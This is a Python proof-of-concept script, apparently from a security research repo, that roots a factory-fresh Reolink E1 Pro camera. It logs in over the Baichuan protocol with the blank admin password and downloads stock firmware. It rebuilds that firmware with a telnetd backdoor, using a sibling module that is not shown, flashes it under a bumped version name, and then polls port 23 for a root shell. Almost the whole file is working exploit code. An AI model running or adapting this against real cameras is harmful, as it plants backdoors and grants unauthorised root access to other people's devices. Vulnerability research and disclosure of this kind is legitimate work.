#!/usr/bin/env python3
# /// script
# requires-python = ">=3.10"
# dependencies = ["pycryptodome"]
# ///
"""Root a factory-fresh Reolink E1 Pro over port 9000 (Baichuan) only.

  uv run main.py probe <camera-ip>
  uv run main.py root  <camera-ip> [stock.pak]

`root` logs in as admin with the blank factory password, downloads the
matching stock firmware from Reolink's download center (unless a stock.pak is
given), rebuilds its app partition with the telnetd backdoor, and uploads it
over Baichuan cmd 67. The camera flashes and reboots on its own.

Protocol framing/crypto ported from starkillerOG/reolink_aio (MIT).
Needs: mksquashfs, unsquashfs, ubinize (mtd-utils).
"""
import hashlib
import json
import os
import re
import shutil
import socket
import struct
import sys
import tempfile
import time
import urllib.request
import zipfile

from Crypto.Cipher import AES

def _load_pak():
    """Load poc/1's main.py as the shared pak build library."""
    import importlib.util
    path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                        "1-unsigned-firmware", "main.py")
    spec = importlib.util.spec_from_file_location("re0link_pak", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


pak = _load_pak()

MAGIC = bytes.fromhex("f0debc0a")
XML_KEY = [0x1F, 0x2D, 0x3C, 0x4B, 0x5A, 0x69, 0x78, 0xFF]
AES_IV = b"0123456789abcdef"
CHUNK = 32768
REOLINK_API = "https://reolink.com/wp-json/reo-v2/download"

LOGIN_XML = """<?xml version="1.0" encoding="UTF-8" ?>
<body>
<LoginUser version="1.1">
<userName>{userName}</userName>
<password>{password}</password>
<userVer>1</userVer>
</LoginUser>
<LoginNet version="1.1">
<type>LAN</type>
<udpPort>0</udpPort>
</LoginNet>
</body>
"""

UPGRADE_FILE_INFO = """<?xml version="1.0" encoding="UTF-8" ?>
<body>
<ConfigFileInfo version="1.1">
<fileName>{file_name}</fileName>
<fileSize>{file_size}</fileSize>
<updateParameter>{update_parameter}</updateParameter>
<channelBits>{channel_bits}</channelBits>
</ConfigFileInfo>
</body>"""

BINARY_DATA_EXTENSION_XML = """<?xml version="1.0" encoding="UTF-8" ?>
<Extension version="1.1">
<binaryData>1</binaryData>
</Extension>
"""


def xor_bc(buf, offset):
    key = bytes(XML_KEY[(offset + i) % 8] ^ offset for i in range(8))
    ks = (key * (len(buf) // 8 + 1))[:len(buf)]
    return bytes(a ^ b for a, b in zip(buf, ks))


def md5_modern(s):
    return hashlib.md5(s.encode()).hexdigest()[:31].upper()


def xml_value(text, tag):
    m = re.search(rf"<{tag}>([^<]*)</{tag}>", text)
    return m.group(1) if m else None


class Baichuan:
    def __init__(self, host, port=9000, timeout=15):
        self.host, self.port, self.timeout = host, port, timeout
        self.sock = None
        self.mess_id = 0
        self.aes_key = None

    def connect(self):
        self.sock = socket.create_connection((self.host, self.port), timeout=self.timeout)
        self.sock.settimeout(self.timeout)

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def _recv_exact(self, n):
        buf = bytearray()
        while len(buf) < n:
            d = self.sock.recv(n - len(buf))
            if not d:
                raise ConnectionError("connection closed")
            buf += d
        return bytes(buf)

    def _recv_message(self):
        head = self._recv_exact(20)
        mess_len = int.from_bytes(head[8:12], "little")
        hlen = 24 if head[18:20] in (b"\x14\x64", b"\x00\x00") else 20
        return head + self._recv_exact(hlen - 20 + mess_len), hlen

    def _decrypt(self, data, hlen, enc_type):
        body = data[hlen:]
        if not body:
            return ""
        off, rt = data[12], data[16:18].hex()
        if (hlen == 20 and rt in ("01dd", "12dd")) or enc_type == "bc":
            return xor_bc(body, off).decode("utf8", "replace")
        if (hlen == 20 and rt in ("02dd", "03dd")) or (hlen == 24 and enc_type == "aes"):
            return AES.new(self.aes_key, AES.MODE_CFB, iv=AES_IV, segment_size=128).decrypt(body).decode("utf8", "replace")
        if rt == "00dd":
            return body.decode("utf8", "replace")
        return xor_bc(body, off).decode("utf8", "replace")

    def send(self, cmd_id, body="", extension="", payload=b"", enc_type="aes",
             message_class="1464", mess_id=None, ch_id=250):
        if mess_id is None:
            self.mess_id = (self.mess_id + 1) % 16777216
            mess_id = self.mess_id
        else:
            self.mess_id = mess_id
        mid = bytes([ch_id]) + mess_id.to_bytes(3, "little")
        ext_b, body_b = extension.encode(), body.encode()
        mess_len = len(ext_b) + len(body_b) + len(payload)
        if message_class == "1465":
            header = MAGIC + struct.pack("<I", cmd_id) + struct.pack("<I", mess_len) + mid + bytes.fromhex("12dc1465")
        else:
            header = MAGIC + struct.pack("<I", cmd_id) + struct.pack("<I", mess_len) + mid + bytes.fromhex("00001464") + struct.pack("<I", len(ext_b))
        if mess_len:
            if enc_type == "bc":
                enc = xor_bc(ext_b, ch_id) + xor_bc(body_b, ch_id)
            else:
                c = AES.new(self.aes_key, AES.MODE_CFB, iv=AES_IV, segment_size=128)
                enc = c.encrypt(ext_b) + c.encrypt(body_b)
            enc += payload
        else:
            enc = b""
        self.sock.sendall(header + enc)
        want_mid = int.from_bytes(mid, "little")
        while True:
            data, hlen = self._recv_message()
            if int.from_bytes(data[4:8], "little") != cmd_id or int.from_bytes(data[12:16], "little") != want_mid:
                continue
            if hlen == 24:
                status = int.from_bytes(data[16:18], "little")
                if status not in (0, 200):
                    raise RuntimeError(f"cmd {cmd_id} status {status}: {self._decrypt(data, hlen, enc_type)[:300]}")
            return self._decrypt(data, hlen, enc_type)

    def login(self, username="admin", password=""):
        resp = self.send(1, message_class="1465", enc_type="bc")
        nonce = xml_value(resp, "nonce")
        if not nonce:
            raise RuntimeError(f"no nonce in reply: {resp[:300]}")
        self.aes_key = md5_modern(f"{nonce}-{password}")[0:16].encode()
        body = LOGIN_XML.format(userName=md5_modern(f"{username}{nonce}"),
                                password=md5_modern(f"{password}{nonce}"))
        return self.send(1, body=body, enc_type="bc")

    def upload_firmware(self, firmware, file_name):
        mess_id = (self.mess_id + 1) % 16777216
        xml = UPGRADE_FILE_INFO.format(file_name=file_name, file_size=len(firmware),
                                       update_parameter=0, channel_bits=0)
        self.send(67, body=xml, enc_type="aes", mess_id=mess_id)
        n = (len(firmware) + CHUNK - 1) // CHUNK
        print(f"uploading {len(firmware)} bytes in {n} chunks")
        for i in range(n):
            self.send(67, extension=BINARY_DATA_EXTENSION_XML,
                      payload=firmware[i * CHUNK:(i + 1) * CHUNK],
                      enc_type="aes", mess_id=mess_id)
            if i % 50 == 0 or i == n - 1:
                print(f"  chunk {i + 1}/{n}")


def _open(url):
    return urllib.request.urlopen(urllib.request.Request(url, headers={"User-Agent": "re0link-poc"}), timeout=30)


def _strip(s):
    return re.sub(r"[（(].*?[）)]", "", s).replace(" ", "")


def download_stock_pak(hardware, model, dest_dir):
    """Download the .pak matching this hardware/model from Reolink's download center."""
    def get_json(url):
        with _open(url) as r:
            return json.load(r)

    sel = get_json(f"{REOLINK_API}/hardware-version/selection-list?lang=en&country=US")
    hw, mod = _strip(hardware), _strip(model)
    hit = next(it for it in sel["items"]
               if _strip(it["title"]) == hw and _strip(it["downloadProduct"]["title"]) == mod)
    fw = get_json(f"{REOLINK_API}/firmware/?dlProductId={hit['downloadProduct']['id']}"
                  f"&hardwareVersion={hit['id']}&lang=en")
    url = fw["data"][0]["firmwares"][0]["url"]
    print(f"firmware: {url}")
    zpath = os.path.join(dest_dir, "stock.zip")
    with _open(url) as r, open(zpath, "wb") as f:
        shutil.copyfileobj(r, f)
    with zipfile.ZipFile(zpath) as z:
        pak_name = next(n for n in z.namelist() if n.endswith(".pak"))
        return z.extract(pak_name, dest_dir)


def pwn_name(stock):
    """Bump the stock pak filename's version so the updater flashes it."""
    parts = os.path.basename(stock).split(".")
    parts[1] = pak.NEWVER
    return ".".join(parts)


def wait_root(ip, timeout=240):
    end = time.time() + timeout
    while time.time() < end:
        try:
            s = socket.create_connection((ip, 23), timeout=2)
            s.settimeout(3)
            s.sendall(b"id\n")
            out = s.recv(512)
            s.close()
            if b"uid=0" in out:
                return out.decode("utf-8", "replace")
        except OSError:
            pass
        time.sleep(2)
    return None


def main():
    if len(sys.argv) < 3:
        raise SystemExit(__doc__)
    cmd, ip = sys.argv[1], sys.argv[2]
    stock = sys.argv[3] if len(sys.argv) > 3 else None

    bc = Baichuan(ip)
    bc.connect()
    try:
        bc.login("admin", "")
        info = bc.send(80, enc_type="aes")
        if cmd == "probe":
            print(info)
            return
        if cmd != "root":
            raise SystemExit(__doc__)

        with tempfile.TemporaryDirectory(prefix="re0link_") as wd:
            if stock is None:
                stock = download_stock_pak(xml_value(info, "hardwareVersion"),
                                           xml_value(info, "name"), wd)
            pwn = os.path.join(wd, "pwn.pak")
            pak.build_pwn(stock, pwn)
            print(f"uploading as {pwn_name(stock)}")
            bc.upload_firmware(open(pwn, "rb").read(), pwn_name(stock))
    finally:
        bc.close()

    if cmd == "root":
        print("upload done; camera flashes and reboots on its own")
        print("waiting for root shell on port 23...")
        print(wait_root(ip) or "no root shell yet")


if __name__ == "__main__":
    main()
